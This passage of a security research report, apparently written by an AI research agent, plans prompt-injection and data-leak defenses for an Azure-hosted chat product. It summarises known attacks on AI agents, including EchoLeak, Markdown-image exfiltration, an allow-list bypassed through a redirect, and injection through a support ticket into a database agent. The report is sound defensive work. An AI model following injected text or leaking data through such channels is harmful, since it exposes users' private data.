- Check the plan against the request. Task adherence (preview) does this with a model; it is itself a detector with the faults of section 2.

### 5.2 What the SDK 2.0.1 offers (from the notes of round 2; not tried)

- Permission handler. The runtime asks the application before a tool runs. The request has a kind (shell, write, read, mcp, url, memory, hook, custom-tool and others). The product's handler `_refuse_every_permission` in `backend/app/agent.py` refuses all. A custom tool raises the kind `custom-tool` with `tool_name` and the arguments, unless the tool sets `skip_permission=True`.
- Hook `on_pre_tool_use`. Can answer allow, deny or ask, can change the arguments, and gets the session id, the tool name and the arguments. This is where to check a query or a path in code and to write an audit line.
- Hook `on_post_tool_use`. Can change the result: a place to cut or scan what a tool returns before the model sees it (a place for a detector on documents).
- Hook `on_user_prompt_submitted`. Can change the prompt or block it: "no model turn runs, no user message is recorded". A place for the input check.
- The `idempotent` flag on a tool declares that repeating has no extra effect. It "does not affect permission checks".
- MCP tools raise permission kind `mcp`; the notes of release v2.0.2 (main branch only) say read-only MCP tools also go through the permission handler.
- Whether hooks work with the Anthropic route and the product's "empty" mode: not tried.
- Limits on the number of tool calls or on cost: I searched `client.py`, `session.py` and `tools.py` of 2.0.1 for names like max turns, max tool calls, iteration limit and budget. I found only an idle timeout for sessions (`session_idle_timeout_seconds`). So no such limit was seen in the Python source (a limit may exist in the runtime outside these files; not checked). INFERENCE: the backend must count tool-start events and stop the run; the product already has a stop path. The main agent searched the whole package afterwards: see its correction in the method note.

### 5.3 Where to enforce, by design (INFERENCE)

| Rule | Where | Why there |
|---|---|---|
| Which tools exist for which team | When the session is built in `agent.py` | A tool that is not given cannot be called |
| Which arguments are allowed | In the tool code and in `on_pre_tool_use` | The model can write any argument |
| Which user the tool acts for | In the tool code, from the signed-in user of the request, never from a model argument | Model arguments can be steered by text. Researcher 11 covers identity |
| Read-only | In the database login, not in code | Code can have bugs; the database refuses a write |
| Confirmation of a write | A permission answer of "ask" turned into a message to the browser, and a new API call for yes or no | Needs a new message type in the stream and a new route (contract change) |
| Count and stop | The backend loop that reads SDK events | The pinned source shows no limit on turns (see the correction of the main agent in the method note) |

## 6. What others do

| Who | What they built | What they chose | What went wrong or changed | Kind of evidence | Link and date |
|---|---|---|---|---|---|
| Microsoft (security response team) | Defenses for Microsoft 365 Copilot and others | Layers: prevention (spotlighting), detection (Prompt Shields), impact limits (labels, blocking exfiltration paths, confirmations). Research on information-flow control (FIDES) | EchoLeak (2025) showed the layers can be chained around | VENDOR CLAIM, READ | https://www.microsoft.com/en-us/msrc/blog/2025/07/how-microsoft-defends-against-indirect-prompt-injection-attacks, 2025-07-29 |
| Researchers of EchoLeak | Case study of Microsoft 365 Copilot | Showed four chained bypasses | Fixed; they propose strict CSP, partitioned prompts, provenance-based access control | ONE ACCOUNT, abstract READ | https://arxiv.org/abs/2509.10540, 2025-09-06 |
| Anthropic | Prompt injection work for browser agents | Training, safeguards, classifiers; tests with its own attacker | Still 1.4 to 2.4 percent success with the new safeguards in its own test; "no browser agent is immune" | MEASURED by its own vendor, READ | https://www.anthropic.com/research/prompt-injection-defenses, 2025-11-24 |
| OpenAI | Link safety for ChatGPT agents | Auto-load only addresses that a public crawler has seen; else ask the user | The earlier `url_safe` was bypassed through a bing.com redirect (Tenable, unfixed at publication) | VENDOR CLAIM, and MEASURED by an outside firm; READ | https://openai.com/index/ai-agent-link-safety, 2026-01-28; https://www.tenable.com/security/research/tra-2025-06, 2025-03-10 |
| Salesforce | AgentForce | CSP corrected; "Trusted URLs" blocks agent links to untrusted domains | The "ForcedLeak" report of 2025-09 | Willison list, READ | https://simonwillison.net/tags/markdown-exfiltration, 2025-09-26 |
| GitLab | GitLab Duo | Links and images only to trusted domains | A leak report in 2025-05 | Willison list, READ | same page, 2025-05-23 |
| Supabase and a Cursor user | An MCP server for a database, used by an agent that reads support tickets | Supabase offered project-scoped mode and feature groups after the report | A database key that skips row-level security; injection through a ticket | ONE ACCOUNT, SNIPPET | https://simonwillison.net/2025/Jul/6/supabase-mcp-lethal-trifecta/, 2025-07-06 |
| Slack and xAI | Slack AI; Grok | Did not treat the report as a fix item | "Intended"; "informational" | Willison list, READ | same page, 2024-08-20 and 2024-12-16 |
| Open WebUI | Open-source chat platform | Plugin "Filter functions" that run on every request: a place for PII scrubbing or logging. Older "Pipelines" marked legacy | No built-in detector; the owner of the instance writes it (search summary) | SNIPPET | https://docs.openwebui.com/features/extensibility/plugin/functions/filter.md, no date |
| LibreChat | Open-source chat platform | Not found for guardrails | | Not found | |
| Microsoft AI Red Team | 80 operations on 100 generative AI products | Eight lessons; a mix of tools and human testers | Says humans stay essential | VENDOR CLAIM, SNIPPET | https://arxiv.org/abs/2501.07238, 2025-01 |

### 6.1 Tools for testing one's own product

| Tool | What it does | License (repository page) | State |
|---|---|---|---|
| PyRIT (Microsoft AI Red Team) | A command-line scanner, a browser GUI and a Python framework; targets HTTP, WebSocket and browser endpoints; supports OpenAI, Anthropic and Azure OpenAI | MIT | The old address `Azure/PyRIT` is archived (2026-03-27) and points to `microsoft/PyRIT`, which looks active (3,333 commits seen). Release date not seen |
| garak (NVIDIA) | A command-line scanner with more than 190 probes: leaks, prompt injection, toxicity, jailbreaks; works with REST endpoints | Apache-2.0 | Release date not seen |
| promptfoo | Red teaming and scanning of LLM apps, reports, checks of pull requests | MIT. The page says the project is now part of OpenAI and "remains open source and MIT licensed" | Release date not seen. Quality testing with promptfoo belongs to Researcher 12 |
| AgentDojo (ETH Zurich), with `agentdojo-inspect` of NIST | A benchmark of agents against injection | MIT (read by the main agent through GitHub's public interface) | Used in the NIST test; the improved version is at `github.com/usnistgov/agentdojo-inspect` (SNIPPET) |

Use: they test a running product through its address, from a developer's computer against a test copy. Cost: they send many prompts, so each run costs model tokens (INFERENCE). Whether they can drive this product's login and streaming format without an adapter: not tried.

## 7. What must be requested

Which rows the earlier reports already hold: the report on the deployment (`Azure 部署调研.md`), in its section 6, lists the Log Analytics workspace, Application Insights, access to a model with the role "Cognitive Services User", outbound access at run time, the allow-list of outbound addresses, and a NAT gateway or firewall. Its line 500 names Defender for Cloud, Azure Policy and Purview as parts of production versions only. The notes on agents and databases list the read-only database user and a review of data. I saw only matching lines of the reports. Everything else below is new.

| Item | What it is, in plain words | Which approach needs it | When | Rough cost | Who usually approves it (INFERENCE unless marked) | What cannot be changed after it is created |
|---|---|---|---|---|---|---|
| Azure AI Content Safety resource | The Azure service that checks text and images for harm and prompt attacks. The backend sends text to it | Filters on input and output; Prompt Shields; Task adherence; image checks on upload | Later, with the first tool or knowledge source. Cheap to ask for with the first request | F0 (free, 5 requests per second) or S0 (1,000 per 10 seconds). Standard text 0.375 USD per 1,000 records, images 0.75 per 1,000 in eastus (price API, 2026-12-07). Prompt Shields meter not seen | Whoever creates resources in the subscription (usually Contributor or Owner); an AI-services policy or review may apply | The region (resources are tied to a region; INFERENCE), its name and endpoint address. The region must offer the feature: for Prompt Shields the region page lists eastus, eastus2, westus, westus2, westus3, centralus, northcentralus, southcentralus and others; check the table in the source |
| A role for the application on that resource | Lets the product's managed identity call the service without a key. Microsoft names "Cognitive Services Users" and "Reader" for users | Same | With the resource | None | Someone who may assign roles (Owner, or User Access Administrator); the deployment report says assigning roles needs rights above Contributor | The role can be changed at any time |
| Network opening to the Content Safety address | The container must reach the service's address. In the default public network nothing is needed. In a restricted network it needs an outbound rule or a private endpoint | Same | With the first use | Private endpoint: hourly price, not read | Network or firewall team. The deployment report lists the same kind of rule for the model address | The network type of the Container Apps environment is chosen at creation (deployment report) |
| Azure Language resource for PII | A second Azure service that finds personal data in text | Only if the owner picks the Azure PII option rather than Presidio | Later | Per record; see 4.3 (check in the source) | As for the resource above | Region and name |
| Approval to send user text to one more service | A privacy or data-owner decision: user messages already go to the model provider; this adds Azure | All Azure filters | Before the first use with real users | None | Privacy or data protection, and the data owner. No source shows this; it is a guess | Not a resource. A refusal blocks the option |
| Open-source filter in the container (Presidio and similar) | Code and model files that run in the product's own container | Presidio, NeMo Guardrails, a small classifier | Later | Container CPU and memory; possibly a larger size than the trial's | Often none, or a review of open-source licenses (MIT and Apache-2.0 are fine here; Llama's license needs the owner) | None |
| Access to download models and packages at build time | Presidio uses language models; classifiers need weights from public sites | Same | At build | None | Firewall team, as the deployment report says for PyPI and GitHub | None |
| A GPU or a larger size for a classifier model | Llama Guard 4 has 12 billion parameters | Only a self-hosted classifier | Later, if ever | Not read | Owners of quota. GPU quota is separate and often small (INFERENCE, not verified) | The workload profile of the environment is set at creation (inference from the deployment report) |
| Microsoft Purview connection for the app | The organization's tool for audit, labels, data loss prevention and review of AI use | If the organization wants AI interactions in its compliance tools | Not for a first build | Licenses not read | Compliance or security office | Not a resource of the product; the setup is the organization's |
| Defender for Cloud plan for AI services | The Azure security product that, per Microsoft, connects with Prompt Shields to give alerts | Optional | Later | Not read | Security team | None |
| Security review of the product | A check by the organization's security people against its rules; may ask for a threat model, a data flow diagram and a test | Every feature that adds tools, knowledge or upload | Before the first launch for real users, and again at large changes | People time; weeks (INFERENCE, not verified) | Security office, sometimes an architecture board | None; the dates move |
| Test by a red team or a penetration test | People attack the running product on purpose. Microsoft's team calls human testers essential (VENDOR CLAIM, SNIPPET). Tools: PyRIT, garak, promptfoo | Tools with write rights, or data of many teams | Before a launch with tools | Time of testers; the tools cost tokens | Security office. Whether an organization demands it for an internal chat: not found | None |
| Approval from the owner of any system a tool writes to | The team that owns the target (a ticket system, a file store, a database) says yes to a write by an agent, and says which login | Tools that change something | When such a tool is planned | None | The system's owner; sometimes a change board | Not applicable; the login's rights can change later |
| A read-only login on each data source | The database refuses any write | Tools that read databases | With the first such tool | None | Database administrator and data owner (the notes on agents and databases list it) | Rights can change any time |
| Review of data classes sent to the agent | The data owner states which tables or files may be shown to a model hosted by someone else | Knowledge and database tools | Before the first tool | None | Data owner, privacy office (the notes on agents and databases list a related review) | A refusal removes the source |
| List of image and link hosts | A list of addresses the answer may load or link to. A product decision, but a review may ask who owns each host | The fix for the way out | Before the first tool | None | The product's owner; security review | None; it is code and a header |
| Place for guardrail logs | Where checks are recorded: what was blocked, which tool was denied. Do not log message text without approval | All | With the first guardrail | Log Analytics: first 5 GB a month free, then 2.30 USD per GB (deployment report) | As for Log Analytics in the deployment report | The workspace's retention can be changed |

Not known and able to change the table: whether an organization's Azure Policy blocks Content Safety or other AI services by default; whether the resource needs a "custom subdomain" for Entra sign-in (known for other Azure AI services; not read for this one; INFERENCE); a start quota (the page gives rate limits only).

## 8. What this means for this product

### 8.1 What is true today

- The chat has no tools, no outside content and no upload. The agent runs in the "empty" mode with a system message of the kind "replace" and a handler that refuses every permission (`backend/app/agent.py`). The one live channel is the image address in Markdown (`frontend/src/ChatMessage.tsx`). A user can attack only their own conversation.
- A filter service would add cost, a new place where text goes, and delay, for little gain today.

### 8.2 Options and what each would change

| Option | What it is | Cost | What changes in the product |
|---|---|---|---|
| 1. Close the image channel now, add nothing else | Section 3.3: A plus F, with E for links | Hours; a test in the browser check | Frontend: `ChatMessage.tsx`. Backend: a header for the page. No change to the API contract or the database |
| 2. Option 1 plus deterministic limits at the tool door | Read-only login; tools given per conversation; `on_pre_tool_use` check of arguments; a counter that stops a run after a number of tool calls; a record of each tool call | Days of work per tool | Backend: `agent.py` (permission handler, hook, counter). Database: a table for tool-call records. Contract: none unless the browser shows tool progress |
| 3. Option 2 plus a confirmation step for writes | The agent proposes; the user presses yes in the browser; the backend then runs it | More work | Contract: a new message type in the stream and a new route for the answer. Frontend: a confirmation card. Backend: a place to hold a pending action. Database: a table of pending actions |
| 4. Add detectors | Prompt Shields on the user message and on tool results; PII checks on input or output | One Azure resource and one role (section 7), price per record, delay per message, one more service that sees user text | Backend: calls before the model and after tools; a setting for the endpoint; a failure rule (open or closed); logging of results |
| 5. Split the agent that reads untrusted text from the agent that holds tools (CaMeL style) | The strongest design in the research | Large; research code; fewer tasks work | A different agent design; not a small change in `agent.py` |

What the evidence favors (INFERENCE; the owner decides): options 1 and 2 give the most reduction for the least cost, because they work whether or not the model is fooled. Option 4 is the least certain for its price: detectors miss careful attacks, are English-first, add delay, and send user text to another service. They may still be worth adding for logging and for the review once tools exist.

### 8.3 A check by the trifecta, per planned feature (INFERENCE)

| Feature | Private data | Untrusted content | Way out | What to remove or limit |
|---|---|---|---|---|
| Chat today | Own conversation | None | Image or link in an answer | Close the image channel |
| Knowledge from files that only the team's editors write | Yes | Low (insiders) | Same | Image channel; review who may write files |
| Knowledge any user can add, or file upload | Yes | Yes | Same, and any tool that sends text | Do not give uploaded content to an agent that has a sending tool or an open image channel |
| Database tool | Yes | Rows may hold text written by users | Image channel; any write tool | Read-only login; views; limit row text from outsiders |
| Code execution | Files in the session | Files | Network from the sandbox | Egress off (the earlier note: the documented safe default) |
| Memory the agent writes | Yes | Yes (poisoning) | Same | Per user; visible and deletable (earlier note) |
| A team's agent definition | Its knowledge | Whoever edits it | Same | A review step and a record of changes (earlier note on agent definitions) |

### 8.4 Where this note adds to or differs from the earlier work

- The first report on knowledge (section 5.7) says injection has no full fix and names EchoLeak and the allow-list, proxy and stripping of images. This note agrees and adds the cases where the allow-list itself failed (the bing.com redirect; `docs.google.com`; the Teams proxy).
- The notes on agent definitions say that the "replace" system message removes the SDK's own guardrail text. The product uses it today, so a later switch to "customize" could bring SDK safety sections back. Not checked.
- The earlier note on files said that Azure AI Content Safety for images was "not read". It is read now: image analysis covers four harm classes with severity levels, limit 4 MB, 50 to 7,200 pixels; it does not detect illegal child abuse images; and multimodal analysis retires on 2027-04-30. It does not look for injection text inside images, as far as the pages say, so that risk stays open (INFERENCE).

## 9. What can only be learned by trying

1. Whether the permission handler and the hooks of SDK 2.0.1 fire with the Anthropic route and "empty" mode, with the kinds and names the notes list.
2. How much delay a Content Safety call adds from the product's container, in the same and in another region.
3. How many of the product's normal messages a detector blocks wrongly (false positives). Microsoft says system prompts and instruction-like text cause false positives.
4. How well Prompt Shields works on the owner's real languages and documents. Microsoft says to test each language.
5. Whether an answer with a Markdown image really triggers a request in the product's browser, and whether options A and F stop it in the browser test.
6. How Claude Haiku 5.5, a small model, behaves under injection in a tool setting. Anthropic's numbers are for other models and a browser setting.
7. Whether a counter of tool calls can stop a run cleanly in the SDK, and what the session holds after a stop.
8. How a confirmation of a write fits the streaming format and a reload of the page.
9. Whether PyRIT, garak or promptfoo can drive this product's login and stream without much glue code.

## Not found or not verified (most important first)

1. A measured delay for Prompt Shields, Content Safety text analysis, Presidio, or any guard library per message. Not found.
2. The price of Prompt Shields. No separate meter in two price queries (`productName eq 'Content Safety'` and `contains(productName, 'Content Safety')`, `eastus`, 2026-12-07; the form `serviceName eq 'Azure AI Content Safety'` returned 0 items). The size of the free tier and of a "text record" was not read.
3. Whether Foundry guardrails cover Claude models in Foundry. The pages say "sold by Azure"; partner models were not confirmed.
4. Whether Azure Policy or an organization's rules restrict Content Safety or other AI services. Not found.
5. What an organization demands before launch (security review, red-team test) for an internal chat with tools. No source; the rows in section 7 are guesses and say so.
6. The full OWASP agent list (a summary only), the full NIST AI 600-1, and Anthropic's own threat list as a page. Not read.
7. A number for the model of this product (Claude Haiku 5.5) against injection. Not found. The nearest, Haiku 4.5 in a browser setting, is in section 2.2.
8. The patterns of the design patterns paper (arXiv 2506.08837). The abstract page did not list them and I did not open the paper.
9. Latest release dates of Presidio, LLM Guard, Guardrails AI, NeMo Guardrails, PyRIT, garak and promptfoo: the repository pages showed none through my tool. Licenses were read from the pages. The main agent filled in the release dates: see the method note.
10. LibreChat guardrails; how Open WebUI filters perform. Only a snippet, or not found.
11. The Purview page on custom apps, its licenses, and how a self-built app sends interactions to it. Not read.
12. Whether the permission handler, hooks and limits of SDK 2.0.1 act as the notes of round 2 say. Nothing was run. My search for tool-call limits covered three Python files only. The main agent searched the whole package: see the method note.
13. Prices of private endpoints, Defender plans and GPU quota. Not read.
14. The numbers passed through the small model: the success rates in section 2.2, the prices in 4.3 and the limits in 4.1. They are marked "check in the source".

## Sources

| Page (full address) | Date shown on the page | Read |
|---|---|---|
| https://genai.owasp.org/llm-top-10/ | No date; translations 2025-03-12 and 2025-07-22; copyright 2025 | READ (descriptions cut) |
| https://genai.owasp.org/top-10-for-agentic-applications-2026/ and https://www.techrepublic.com/article/news-owasp-ai-agent-risk-list/ | No date seen | SNIPPET |
| https://learn.microsoft.com/en-us/azure/ai-services/content-safety/concepts/jailbreak-detection | ms.date 2026-08-28; updated 2026-11-24 | READ |
| https://learn.microsoft.com/en-us/azure/ai-services/content-safety/overview | ms.date 2026-11-06; updated 2026-11-30 | READ |
| https://learn.microsoft.com/en-us/azure/ai-services/content-safety/region-availability | ms.date 2026-09-18; updated 2026-11-30 | READ |
| https://learn.microsoft.com/en-us/azure/foundry/guardrails/guardrails-overview | updated 2026-11-30 | READ |
| https://learn.microsoft.com/en-us/azure/foundry-classic/foundry-models/concepts/content-filter | ms.date 2026-08-04 | READ |
| https://learn.microsoft.com/en-us/azure/ai-services/content-safety/concepts/task-adherence | updated 2026-11-24 | READ |
| https://learn.microsoft.com/en-us/azure/ai-services/language-service/personally-identifiable-information/overview | ms.date 2026-06-30 | READ |
| https://learn.microsoft.com/en-us/purview/ai-microsoft-purview | updated 2026-06-25 | READ |
| https://prices.azure.com/api/retail/prices?$filter=productName eq 'Content Safety' and armRegionName eq 'eastus' (and the `contains(productName, 'Content Safety')` form; the `serviceName eq 'Azure AI Content Safety'` form returned 0 items) | Query date 2026-12-07; meter start dates 2023-10 to 2024-11 | READ (the `contains` query was cut at 100,000 characters) |
| https://prices.azure.com/api/retail/prices?$filter=productName eq 'Azure Language' and armRegionName eq 'eastus' | Query date 2026-12-07 | READ |
| https://www.microsoft.com/en-us/msrc/blog/2025/07/how-microsoft-defends-against-indirect-prompt-injection-attacks | 2025-07-29 | READ |
| https://simonwillison.net/2025/Jun/16/the-lethal-trifecta/ | 2025-06-16 | READ |
| https://simonwillison.net/tags/markdown-exfiltration | Entries dated 2024-08 to 2026-07 | READ |
| https://simonwillison.net/2025/Jul/6/supabase-mcp-lethal-trifecta/ | 2025-07-06 | SNIPPET |
| https://arxiv.org/abs/2503.18813 (CaMeL) | 2025-03-24; v2 2025-06-24 | READ (abstract) |
| https://arxiv.org/abs/2506.08837 (design patterns) | 2025-06-10; v3 2025-06-27 | READ (abstract) |
| https://arxiv.org/abs/2510.09023 (The Attacker Moves Second) | 2025-10-10 | SNIPPET |
| https://arxiv.org/abs/2504.11168 (Bypassing LLM Guardrails) | 2025-04-15; v3 2025-07-14 | READ (abstract); numbers SNIPPET |
| https://arxiv.org/abs/2509.10540 (EchoLeak) | 2025-09-06 | READ (abstract) |
| https://arxiv.org/abs/2603.15714 (public competition on indirect injection) | 2026-03-16 | READ (abstract) |
| https://www.nist.gov/news-events/news/2025/01/technical-blog-strengthening-ai-agent-hijacking-evaluations | 2025-01-17; updated 2025-12-19 | READ |
| https://www.nist.gov/itl/ai-risk-management-framework | No date; AI 600-1 released 2024-07-26 | READ (landing page only) |
| https://www.anthropic.com/research/prompt-injection-defenses | 2025-11-24 | READ |
| https://claude.com/blog/claude-in-chrome-generally-available and press on newer Opus models | No date seen | SNIPPET (not used for claims above) |
| https://openai.com/index/ai-agent-link-safety | 2026-01-28 | READ |
| https://www.tenable.com/security/research/tra-2025-06 | 2025-03-10 | READ |
| https://embracethered.com/blog/posts/2023/anthropic-fixes-claude-data-exfiltration-via-images | 2023-08-01 (older) | READ |
| https://github.com/remarkjs/react-markdown | No date | READ |
| https://github.com/microsoft/presidio | No release date seen; MIT | READ |
| https://github.com/protectai/llm-guard | Archived 2026-07-09; MIT | READ |
| https://github.com/guardrails-ai/guardrails | Notice 2026-07-06; Apache-2.0 | READ |
| https://github.com/NVIDIA-NeMo/Guardrails | Version 0.25.0 seen; Apache-2.0 | READ |
| https://github.com/microsoft/PyRIT and https://github.com/Azure/PyRIT | Old address archived 2026-03-27; MIT | READ |
| https://github.com/NVIDIA/garak | No release date seen; Apache-2.0 | READ |
| https://github.com/promptfoo/promptfoo | No release date seen; MIT | READ |
| https://huggingface.co/meta-llama/Llama-Guard-4-12B | License effective 2025-04-05 | READ |
| https://arxiv.org/abs/2501.07238 and https://www.microsoft.com/en-us/security/blog/2025/01/13/3-takeaways-from-red-teaming-100-generative-ai-products/ | 2025-01-13 | SNIPPET |
| https://docs.openwebui.com/features/extensibility/plugin/functions/filter.md | No date | SNIPPET |
| `backend/app/agent.py`, `frontend/src/ChatMessage.tsx`, `frontend/package.json`, `docs/tasks.md` (this repository) | Working copy of 2026-12-07 | READ (the parts named) |
| The notes `sdk_2_0_1_from_its_source.md`, and those on agents and databases, cache, files and agent definitions | Notes of rounds 1 to 3 | READ (matching lines and parts) |
| `docs/research/reports/Azure 部署调研.md` and `知识库调研.md` | 2026-12 | READ (matching lines only) |
